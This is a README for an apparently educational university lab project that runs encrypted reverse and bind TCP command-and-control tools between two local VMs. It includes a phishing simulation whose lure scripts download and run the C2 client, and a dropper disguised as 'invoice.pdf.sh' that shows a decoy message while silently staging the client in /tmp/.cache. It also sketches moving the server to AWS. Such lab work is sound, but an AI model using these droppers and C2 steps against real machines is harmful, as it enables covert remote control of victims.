# C2 Lab Project - Educational Reverse & Bind TCP C2 with Phishing Simulation

> **Educational Purpose Only** - This project is designed for a university Network Security lab in an isolated virtual environment. All testing is strictly confined to local VMs.

---

## 📁 Project Structure

```
c2_lab_project/
├── protocol.py                 # Shared encrypted protocol (Fernet + length-prefixed framing)
├── reverse_c2/                 # Reverse TCP C2 (victim connects to attacker)
│   ├── server.py               # Runs on Attacker (listens for connections)
│   └── client.py               # Runs on Victim (connects to attacker)
├── bind_c2/                    # Bind TCP C2 (attacker connects to victim)
│   ├── victim_listener.py      # Runs on Victim (listens for connections)
│   └── attacker_client.py      # Runs on Attacker (connects to victim)
├── phishing/                   # Phishing Initial Access Simulation
│   ├── http_server.py          # Custom HTTP server (serves lure + client with param injection)
│   ├── update_helper.py        # Python lure script (downloads & runs C2 client)
│   ├── update_helper.sh        # Bash lure script (alternative)
│   └── invoice.pdf.sh          # Disguised dropper (served via python3 -m http.server)
├── captures/                   # PCAP files from traffic captures
├── test_protocol.py            # Protocol unit tests
├── test_reverse_c2.py          # Integration test for Reverse C2
├── PROJECT_REPORT.md           # Detailed project report
└── README.md                   # This file
```

---

## 🔐 Shared Encryption Key

All components use a **pre-shared Fernet key** (AES-128-CBC + HMAC-SHA256). Generate once:

```bash
python3 -c "from cryptography.fernet import Fernet; print(Fernet.generate_key().decode())"
```

**Example key:** `HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E=`

> ⚠️ Save this key! All components (`--key`) must use the exact same key.

---

## 🖥️ Lab Environment

| Role | Hostname | IP | User | Remote Dir |
|------|----------|-----|------|------------|
| **Attacker (Kali)** | `attacker` | `192.168.1.23` | `hazem` | `~/c2_lab` |
| **Victim (Kali)** | `victim` | `192.168.1.21` | `hazem` | `~/c2_lab` |

**SSH Access:** Passwordless SSH configured for both `attacker` and `victim`.

---

## 🚀 Quick Start - Deploy to VMs

```bash
# From local workspace (macOS)
cd ~/Desktop/c2_lab_project

# Sync entire project to both VMs
scp -r . attacker:~/c2_lab/
scp -r . victim:~/c2_lab/
```

---

## 📋 Scenario 1: Reverse TCP C2

**Topology:** Victim → Attacker (Victim initiates connection)

### On Attacker (192.168.1.23) - Terminal 1: Start PCAP Capture
```bash
# Ensure captures directory exists
ssh attacker "mkdir -p ~/c2_lab/captures"

# Start capture (replace <SUDO_PASSWORD> with actual sudo password)
ssh attacker "echo <SUDO_PASSWORD> | sudo -S tshark -i any -f 'tcp port 4444' -w ~/c2_lab/captures/reverse_c2.pcap"
```

### On Attacker (192.168.1.23) - Terminal 2: Start C2 Server
```bash
ssh attacker "cd ~/c2_lab && python3 reverse_c2/server.py --host 0.0.0.0 --port 4444 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E="
```

### On Victim (192.168.1.21) - Terminal 3: Run C2 Client
```bash
ssh victim "cd ~/c2_lab && python3 reverse_c2/client.py --host 192.168.1.23 --port 4444 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E="
```

### On Attacker (Terminal 2) - Interact with C2
```
c2> whoami
c2> pwd
c2> ls
c2> sysinfo
c2> exit
```

### Stop Capture & Pull PCAP
```bash
# Ctrl+C the tshark on Attacker Terminal 1, then fix permissions and pull:
ssh attacker "echo <SUDO_PASSWORD> | sudo -S chmod 644 ~/c2_lab/captures/reverse_c2.pcap"
scp attacker:~/c2_lab/captures/reverse_c2.pcap ./captures/
```

---

## 📋 Scenario 2: Bind TCP C2

**Topology:** Attacker → Victim (Attacker initiates connection to victim listener)

### On Victim (192.168.1.21) - Terminal 1: Start PCAP Capture
```bash
# Ensure captures directory exists
ssh victim "mkdir -p ~/c2_lab/captures"

# Start capture (replace <SUDO_PASSWORD> with actual sudo password)
ssh victim "echo <SUDO_PASSWORD> | sudo -S tshark -i any -f 'tcp port 5555' -w ~/c2_lab/captures/bind_c2.pcap"
```

### On Victim (192.168.1.21) - Terminal 2: Start Listener
```bash
ssh victim "cd ~/c2_lab && python3 bind_c2/victim_listener.py --host 0.0.0.0 --port 5555 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E="
```

### On Attacker (192.168.1.23) - Terminal 3: Run Attacker Client
```bash
ssh attacker "cd ~/c2_lab && python3 bind_c2/attacker_client.py --host 192.168.1.21 --port 5555 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E="
```

### On Attacker (Terminal 3) - Interact with C2
```
c2> whoami
c2> pwd
c2> ls
c2> sysinfo
c2> exit
```

### Stop Capture & Pull PCAP
```bash
# Ctrl+C the tshark on Victim Terminal 1, then fix permissions and pull:
ssh victim "echo <SUDO_PASSWORD> | sudo -S chmod 644 ~/c2_lab/captures/bind_c2.pcap"
scp victim:~/c2_lab/captures/bind_c2.pcap ./captures/
```

---

## 📋 Scenario 3: Phishing Initial Access Simulation

**Topology:** Victim browses to Attacker's HTTP server → downloads lure → lure downloads & runs Reverse C2 client → connects back to Attacker

### On Attacker (192.168.1.23) - Terminal 1: Start PCAP Capture
```bash
# Ensure captures directory exists
ssh attacker "mkdir -p ~/c2_lab/captures"

# Start capture (replace <SUDO_PASSWORD> with actual sudo password)
ssh attacker "echo <SUDO_PASSWORD> | sudo -S tshark -i any -f 'tcp port 4444 or tcp port 8080' -w ~/c2_lab/captures/phishing.pcap"
```

### On Attacker (192.168.1.23) - Terminal 2: Start HTTP Server (serves lure + reverse client)
```bash
# Option 1: Custom HTTP server with parameter injection (recommended)
ssh attacker "cd ~/c2_lab && python3 phishing/http_server.py --host 0.0.0.0 --port 8080 --c2-host 192.168.1.23 --c2-port 4444 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E="

# Option 2: Simple HTTP server serving ~/c2_lab (for invoice.pdf.sh dropper)
# ssh attacker "cd ~/c2_lab && python3 -m http.server 8080"
```

### On Attacker (192.168.1.23) - Terminal 3: Start Reverse C2 Server (for the phishing callback)
```bash
ssh attacker "cd ~/c2_lab && python3 reverse_c2/server.py --host 0.0.0.0 --port 4444 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E="
```

### On Victim (192.168.1.21) - Terminal 4: Simulate User Running Lure
```bash
# Option A: Using Python lure (downloads and runs client via custom HTTP server)
ssh victim "cd ~/c2_lab && python3 phishing/update_helper.py --host 192.168.1.23 --port 4444 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E= --http-port 8080"

# Option B: Using Bash lure (alternative, via custom HTTP server)
ssh victim "cd ~/c2_lab && chmod +x phishing/update_helper.sh && ./phishing/update_helper.sh --host 192.168.1.23 --port 4444 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E="

# Option C: Browser-based phishing (disguised dropper invoice.pdf.sh)
# 1. Attacker: python3 -m http.server 8080 (serving ~/c2_lab with invoice.pdf.sh)
# 2. Victim: Open Firefox → http://192.168.1.23:8080/invoice.pdf.sh → Save to ~/Downloads
# 3. Victim: bash ~/Downloads/invoice.pdf.sh
#    (Prints "Opening invoice.pdf...", silently downloads protocol.py & client.py to /tmp/.cache,
#     launches client.py in background with PYTHONPATH, then exits)
# 4. Verify on Victim: ls -la /tmp/.cache && ps aux | grep client.py
```

### On Attacker (Terminal 3) - Interact with C2 (after callback)
```
c2> whoami
c2> pwd
c2> ls
c2> sysinfo
c2> exit
```

### Stop Capture & Pull PCAP
```bash
# Ctrl+C the tshark on Attacker Terminal 1, then fix permissions and pull:
ssh attacker "echo <SUDO_PASSWORD> | sudo -S chmod 644 ~/c2_lab/captures/phishing.pcap"
scp attacker:~/c2_lab/captures/phishing.pcap ./captures/
```

---

## 🧪 Running Tests

### Protocol Unit Tests
```bash
python3 test_protocol.py
```

### Reverse C2 Integration Test (local loopback)
```bash
python3 test_reverse_c2.py
```

---

## 📦 Phase 2: AWS EC2 Deployment (Placeholder)

All scripts accept `--host` and `--port` CLI arguments (no hardcoded IPs). For Phase 2:

1. Launch EC2 instance (Ubuntu/Kali)
2. Configure Security Group: allow inbound TCP 4444 (Reverse), 5555 (Bind), 8080 (HTTP)
3. Deploy `reverse_c2/server.py` to EC2
4. Update victim client `--host` to EC2 public IP
5. Test across internet (with VPN/SSH tunnel as needed)

See `PROJECT_REPORT.md` for detailed Phase 2 deployment section.

---

## 🔧 Protocol Specification

| Layer | Implementation |
|-------|----------------|
| **Encryption** | Fernet (AES-128-CBC + HMAC-SHA256) |
| **Key Format** | 32-byte URL-safe base64 |
| **Framing** | 4-byte big-endian length prefix (`struct.pack('!I', len)`) |
| **Message Format** | `[4-byte length][encrypted payload]` |
| **Max Message** | 10 MB (sanity check) |

---

## ⚠️ Important Notes

- **Educational use only** - Isolated lab environment
- All traffic is encrypted; PCAPs show encrypted payloads only
- Use `tshark -r capture.pcap -V` to analyze packet structure
- Clean exit: always use `exit` command to close connections properly
- If connections hang, check firewall rules on VMs (`sudo ufw status`)

---

## 📄 License

University Network Security Lab Project - Educational Purposes Only